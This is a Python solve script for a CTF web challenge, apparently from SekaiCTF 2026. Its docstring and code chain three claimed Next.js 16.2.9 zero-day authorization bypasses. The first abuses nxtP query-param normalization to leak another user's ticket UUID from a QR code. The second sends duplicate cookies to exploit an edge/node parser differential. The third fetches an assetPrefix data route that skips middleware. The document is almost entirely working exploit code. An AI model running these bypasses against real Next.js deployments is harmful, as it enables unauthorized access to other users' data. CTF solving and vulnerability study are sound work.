#!/usr/bin/env python3
"""
Migurimental (SekaiCTF 2026) — full solve chain.

Three Next.js 16.2.9 0day primitives, no JWT secret needed:

 1. nxtP query-param normalization differential (leak miku's ticket_uuid):
    The edge middleware adapter rewrites `nxtP<key>` -> `<key>` (normalizeNextQueryParam),
    OVERRIDING the real value, but getServerSideProps reads the raw URL.
    GET /access-card?id=1&nxtPid=<mySub>  with my session:
      middleware sees id=<mySub> (== session.sub) -> passes id-check
      getSSP sees query.id="1" -> findById(1) -> miku -> QR of miku.ticketUuid

 2. cookie parser differential (first half via /backroom):
    edge request.cookies.get() = LAST duplicate; node req.cookies = FIRST duplicate.
    Cookie: session=<jwt>; ticket_uuid=<MIKU>; ticket_uuid=<MINE>
      edge ticket-check: LAST = mine == session.ticketUuid -> passes
      node getSSP findByTicketUuid(FIRST = MIKU) -> id 1 -> first flag half

 3. assetPrefix data-route decoupling (second half via stage2):
    backstage2 assetPrefix '/cdn'; matcher ['/'] doesn't match /cdn/...; router
    strips /cdn AFTER the middleware decision.
    GET /cdn/_next/data/<bs2_buildId>/index.json  (no x-real-migu) -> second half
"""
import sys, re, base64, argparse, random, string, io
import requests

def log(*a): print(*a, file=sys.stderr, flush=True)

def sess(no_proxy):
    s = requests.Session()
    if no_proxy:
        s.trust_env = False
        s.proxies = {"http": None, "https": None}
    return s

def parse_setcookies(resp):
    """Return dict name->rawvalue from Set-Cookie headers (preserves exact value)."""
    out = {}
    for h in resp.raw.headers.getlist("Set-Cookie") if hasattr(resp.raw.headers, "getlist") else resp.headers.get("Set-Cookie","").split("\n"):
        m = re.match(r"\s*([^=]+)=([^;]*)", h)
        if m: out[m.group(1).strip()] = m.group(2)
    return out

def flag_overlay(html):
    m = re.search(r'flag-overlay[^>]*>(.*?)</div>', html, re.S)
    return m.group(1).strip() if m else None

def decode_qr(png_bytes):
    import numpy as np, cv2
    arr = np.frombuffer(png_bytes, np.uint8)
    img = cv2.imdecode(arr, cv2.IMREAD_GRAYSCALE)
    det = cv2.QRCodeDetector()
    for scale in (1, 2, 3, 4, 6):
        big = cv2.resize(img, None, fx=scale, fy=scale, interpolation=cv2.INTER_NEAREST) if scale > 1 else img
        data, _, _ = det.detectAndDecode(big)
        if data:
            return data
    # fallback: pyzbar
    try:
        from pyzbar.pyzbar import decode as zdec
        from PIL import Image
        r = zdec(Image.open(io.BytesIO(png_bytes)))
        if r: return r[0].data.decode()
    except Exception:
        pass
    return None

def solve(stage1, stage2, no_proxy):
    s = sess(no_proxy)
    # 1) register
    u = "miguri_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=10))
    p = "password_" + "".join(random.choices(string.ascii_lowercase, k=10))
    r = s.post(f"{stage1}/api/register", data={"username": u, "password": p},
               allow_redirects=False)
    cks = parse_setcookies(r)
    session_tok = cks.get("session"); my_uuid = cks.get("ticket_uuid")
    my_id = re.search(r"id=(\d+)", r.headers.get("Location", "")).group(1)
    log(f"[*] registered {u} id={my_id} my_uuid={my_uuid}")
    if not session_tok: raise SystemExit("register failed (no session cookie)")

    # 2) leak miku's ticket_uuid: nxtPid overrides id for the middleware only
    r = s.get(f"{stage1}/access-card", params={"id": "1", "nxtPid": my_id},
              headers={"Cookie": f"session={session_tok}; ticket_uuid={my_uuid}"},
              allow_redirects=False)
    if r.status_code != 200:
        raise SystemExit(f"access-card leak failed: {r.status_code} {r.headers.get('Location')}")
    if "miku" not in r.text:
        log("[!] warning: 'miku' not in access-card response")
    m = re.search(r"data:image/png;base64,([A-Za-z0-9+/=]+)", r.text)
    if not m: raise SystemExit("no QR data-url in access-card response")
    miku_uuid = decode_qr(base64.b64decode(m.group(1)))
    if not miku_uuid: raise SystemExit("QR decode failed")
    miku_uuid = miku_uuid.strip()
    log(f"[+] leaked miku ticket_uuid = {miku_uuid}")

    # 3) first half via /backroom (cookie differential: miku FIRST, mine LAST)
    cookie = f"session={session_tok}; ticket_uuid={miku_uuid}; ticket_uuid={my_uuid}"
    r = s.get(f"{stage1}/backroom", headers={"Cookie": cookie}, allow_redirects=False)
    first = flag_overlay(r.text)
    if not first: raise SystemExit(f"backroom failed: {r.status_code} body={r.text[:200]}")
    log(f"[+] first half  = {first!r}")

    # 4) second half via stage2 assetPrefix data-route bypass
    rej = s.get(f"{stage2}/rejected", allow_redirects=False)
    bid = re.search(r'"buildId":"([^"]+)"', rej.text).group(1)
    log(f"[*] stage2 buildId = {bid}")
    r = s.get(f"{stage2}/cdn/_next/data/{bid}/index.json", allow_redirects=False)
    second = flag_overlay(r.text)
    if not second: raise SystemExit(f"stage2 failed: {r.status_code} body={r.text[:200]}")
    log(f"[+] second half = {second!r}")

    return first + second

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--stage1", default="http://127.0.0.1:18080")
    ap.add_argument("--stage2", default="http://127.0.0.1:18081")
    ap.add_argument("--no-proxy", action="store_true", help="bypass HTTP(S)_PROXY (local oracle)")
    ap.add_argument("--nonce", default=None, help="echo a verify nonce alongside the flag")
    a = ap.parse_args()
    flag = solve(a.stage1, a.stage2, a.no_proxy)
    print("FLAG:", flag)
    if a.nonce:
        print("VERIFY-" + a.nonce)
